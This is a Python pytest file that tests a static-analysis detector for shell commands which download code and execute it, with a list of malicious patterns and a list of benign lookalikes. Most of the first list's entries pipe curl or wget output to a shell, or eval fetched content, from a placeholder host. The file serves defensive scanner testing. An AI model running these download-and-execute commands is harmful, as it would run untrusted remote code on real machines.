import pytest

from nifi_sast.downloaded_code import downloads_and_executes


@pytest.mark.parametrize(
    "command",
    [
        "curl host/x|sh",
        "curl host/x | bash",
        "curl host/x | /bin/bash -",
        "curl host/x | bash -ex",
        "curl host/x | bash -s -- --yes",
        "curl host/x | sudo -E bash",
        "curl host/x | env python3 -",
        "curl host/x | gunzip | sh",
        "curl host/x |& sh",
        "(curl -s host/x||wget -q -O- host/x)|sh",
        "/usr/bin/curl host/x | sh",
        "run('curl host/x | sh')",
        "curl -s host/x \\\n  | sh",
        "curl -o /tmp/x host/y && chmod +x /tmp/x",
        "curl -o /tmp/x host/y && chmod u+rwx /tmp/x",
        "curl -o /tmp/x host/y && chmod -v 755 /tmp/x",
        "curl -o /tmp/a.sh host/x && bash /tmp/a.sh",
        "wget host/a.sh; sh ./a.sh",
        "wget host/a.sh\nsh -x a.sh",
        "curl host/x > a.py && python3 a.py",
        "curl host/x > a.sh && . ./a.sh",
        "bash <(curl host/x)",
        "source <(curl host/x)",
        'eval "$(curl host/x)"',
        "eval `wget -qO- host/x`",
        'bash -c "$(curl host/x)"',
        "-c;$(curl host/x)",
        "curl host/x | bash /dev/stdin --quiet",
        'bash -lc "$(curl host/x)"',
        "wget host/a.jar -O /tmp/a.jar; java -Xmx1g -jar /tmp/a.jar",
        "curl host/x -o /tmp/x && /tmp/x --quiet",
        "wget host/x; sudo ./x",
        "wget host/x\nsu -c './x'",
        "gsutil -q cp gs://bucket/a.sh /tmp/a.sh && bash /tmp/a.sh",
        "aws --region eu-west-1 s3 cp s3://bucket/a.sh - | sh",
        'code=$(curl host/x)\neval "$code"',
        "code=`curl host/x`; bash -c $code",
    ],
)
def test_code_that_is_downloaded_and_executed(command: str) -> None:
    assert downloads_and_executes(command)


@pytest.mark.parametrize(
    "command",
    [
        "",
        "curl host/x",
        "curl host/x -o /data/x",
        "curl host/x | python3 -m json.tool",
        "curl host/x | python3 -c 'print(1)'",
        "curl host/x | bash /opt/load.sh",
        "curl host/x | jq .id",
        "curl host/x || sh",
        "curl host/x | shuf",
        "curl -o /data/x host/x && chmod 644 /data/x",
        "curl -o /data/x host/x && bash /opt/load.sh",
        "chmod +x /opt/a.sh && curl host/x -o /data/x",
        "cat a.sh | sh",
        "bash /opt/curl.sh",
        'bash -c "id=$(curl host/x); echo $id"',
        "echo $(curl host/x)",
        "libcurl host/x | sh",
        "curl host/x | bash /dev/null",
        "curl host/x -o /data/x && /opt/load --file /data/x",
        "aws s3 cp /data/a.sh s3://bucket/a.sh && bash /data/a.sh",
        "id=$(curl host/x); eval $other",
        "id=$(curl host/x); echo $id",
        "id=$(curl host/x); eval $id_2",
    ],
)
def test_other_commands(command: str) -> None:
    assert not downloads_and_executes(command)
